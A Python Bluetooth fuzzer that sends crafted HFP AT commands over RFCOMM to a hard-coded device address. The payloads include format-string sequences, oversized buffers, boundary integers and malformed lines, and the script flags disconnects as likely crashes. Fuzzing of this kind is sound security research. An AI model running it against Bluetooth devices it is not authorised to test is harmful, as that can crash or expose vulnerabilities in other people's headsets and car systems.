#!/usr/bin/env python3
"""
HFP AT Command Fuzzer - CLI version using rfcomm tool
Works around pybluez issues on some Kali setups
"""

import subprocess
import time
import os
import signal
import sys
from datetime import datetime

TARGET_MAC = "14:85:54:03:1F:B7"
HFP_CHANNEL = 7
RFCOMM_DEV = "/dev/rfcomm0"

def cleanup():
    """Release RFCOMM connections"""
    subprocess.run(["rfcomm", "release", "all"],
                   capture_output=True, timeout=5)
    time.sleep(0.5)

def connect_rfcomm(mac, channel, timeout=10):
    """Connect RFCOMM using CLI tool"""
    cleanup()

    # Start rfcomm connect in background
    proc = subprocess.Popen(
        ["rfcomm", "connect", "hci0", mac, str(channel)],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )

    # Wait for device to appear
    start = time.time()
    while time.time() - start < timeout:
        if os.path.exists(RFCOMM_DEV):
            time.sleep(0.3)  # Give it a moment to stabilize
            return proc
        time.sleep(0.2)

    proc.kill()
    return None

def send_payload(payload, timeout=2):
    """Send payload via /dev/rfcomm0"""
    if not os.path.exists(RFCOMM_DEV):
        return None, "device_not_found"

    try:
        # Write payload
        with open(RFCOMM_DEV, 'wb', buffering=0) as f:
            if isinstance(payload, str):
                payload = payload.encode('latin-1')
            f.write(payload)

        time.sleep(0.3)

        # Read response with timeout
        response = b""
        try:
            with open(RFCOMM_DEV, 'rb', buffering=0) as f:
                # Set non-blocking
                import fcntl
                fd = f.fileno()
                fl = fcntl.fcntl(fd, fcntl.F_GETFL)
                fcntl.fcntl(fd, fcntl.F_SETFL, fl | os.O_NONBLOCK)

                start = time.time()
                while time.time() - start < timeout:
                    try:
                        chunk = f.read(1024)
                        if chunk:
                            response += chunk
                        else:
                            break
                    except BlockingIOError:
                        time.sleep(0.1)
                        if response:
                            break
        except Exception as e:
            pass

        return response, None

    except Exception as e:
        return None, str(e)

def generate_payloads():
    """Generate fuzz payloads"""
    payloads = []

    # HFP Commands
    cmds = ["AT+BRSF", "AT+CIND", "AT+CMER", "AT+CHLD", "AT+CLIP",
            "AT+CCWA", "AT+COPS", "AT+CLCC", "AT+BVRA", "AT+VGS",
            "AT+VGM", "AT+NREC", "AT+BTRH", "ATD", "AT+CHUP", "ATA"]

    # Format strings
    fmt = ["%s", "%n", "%x", "%p", "%s%s%s%s", "%n%n%n%n",
           "%08x."*10, "%.1000d", "%1$n%2$n"]

    # Integers
    ints = ["0", "-1", "2147483647", "4294967295", "999999999999"]

    # Buffers
    bufs = ["A"*64, "A"*256, "A"*1024, "A"*4096]

    # Basic commands
    for cmd in cmds:
        payloads.append((cmd, f"{cmd}\r\n", "basic"))
        payloads.append((cmd, f"{cmd}?\r\n", "query"))
        payloads.append((cmd, f"{cmd}=?\r\n", "test"))

        # Format strings
        for f in fmt:
            payloads.append((cmd, f"{cmd}={f}\r\n", "fmt"))

        # Integers
        for i in ints:
            payloads.append((cmd, f"{cmd}={i}\r\n", "int"))

        # Buffers
        for b in bufs:
            payloads.append((cmd, f"{cmd}={b}\r\n", "buf"))

    # Malformed
    malformed = [
        "AT\r\n",
        " AT+BRSF=1\r\n",
        "AT +BRSF=1\r\n",
        "at+brsf=1\r\n",
        "AT+BRSF=1\r",
        "AT+BRSF=1\n",
        "AT+BRSF=\x00\x00\r\n",
        "AT+" + "A"*256 + "=1\r\n",
    ]
    for m in malformed:
        payloads.append(("MALFORM", m, "malform"))

    return payloads

def run_fuzzer(mac, channel, delay=0.5, log_path=None):
    """Main fuzzer loop"""
    payloads = generate_payloads()
    total = len(payloads)

    print(f"[*] HFP AT Fuzzer (CLI version)")
    print(f"[*] Target: {mac} Channel: {channel}")
    print(f"[*] Payloads: {total}")
    print()

    log = open(log_path, 'w') if log_path else None

    crashes = []
    reconnect_count = 0

    # Initial connection
    print("[*] Connecting...")
    proc = connect_rfcomm(mac, channel)
    if not proc:
        print("[!] Initial connection failed")
        return
    print("[+] Connected")

    for i, (cmd, payload, cat) in enumerate(payloads):
        if i % 25 == 0:
            print(f"[*] Progress: {i}/{total} ({100*i/total:.0f}%)")

        # Check if still connected
        if not os.path.exists(RFCOMM_DEV):
            print(f"[!] Connection lost at payload {i}, reconnecting...")
            crashes.append((i, cmd, payload[:50], "disconnect"))
            proc = connect_rfcomm(mac, channel)
            if not proc:
                print("[!] Reconnect failed - device may be crashed")
                crashes.append((i, cmd, payload[:50], "reconnect_fail"))
                time.sleep(3)
                proc = connect_rfcomm(mac, channel)
                if not proc:
                    print("[!!!] DEVICE UNRESPONSIVE - CRASH LIKELY")
                    break
            reconnect_count += 1

        # Send payload
        display = repr(payload[:40]) if len(payload) > 40 else repr(payload)
        resp, err = send_payload(payload)

        if err:
            entry = f"[{i:04d}] {cmd:12s} | {cat:8s} | {display:35s} | ERR: {err}"
        else:
            resp_str = resp[:50].decode('latin-1', errors='replace') if resp else "<empty>"
            entry = f"[{i:04d}] {cmd:12s} | {cat:8s} | {display:35s} | {resp_str}"

        if log:
            log.write(entry + "\n")
            log.flush()

        time.sleep(delay)

    # Cleanup
    if proc:
        proc.kill()
    cleanup()

    # Summary
    print()
    print("=" * 60)
    print(f"[*] COMPLETE - {total} payloads")
    print(f"[*] Disconnects/Crashes: {len(crashes)}")
    print(f"[*] Reconnects: {reconnect_count}")

    if crashes:
        print("\n[!] CRASH EVENTS:")
        for idx, cmd, payload, reason in crashes[:10]:
            print(f"    [{idx}] {cmd}: {reason}")

    if log:
        log.close()
        print(f"\n[*] Log: {log_path}")

def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument('-t', '--target', default=TARGET_MAC)
    parser.add_argument('-c', '--channel', type=int, default=HFP_CHANNEL)
    parser.add_argument('-d', '--delay', type=float, default=0.4)
    parser.add_argument('-l', '--log', default=f"/tmp/hfp_fuzz_{datetime.now().strftime('%H%M%S')}.log")
    args = parser.parse_args()

    try:
        run_fuzzer(args.target, args.channel, args.delay, args.log)
    except KeyboardInterrupt:
        print("\n[*] Interrupted")
        cleanup()

if __name__ == "__main__":
    main()
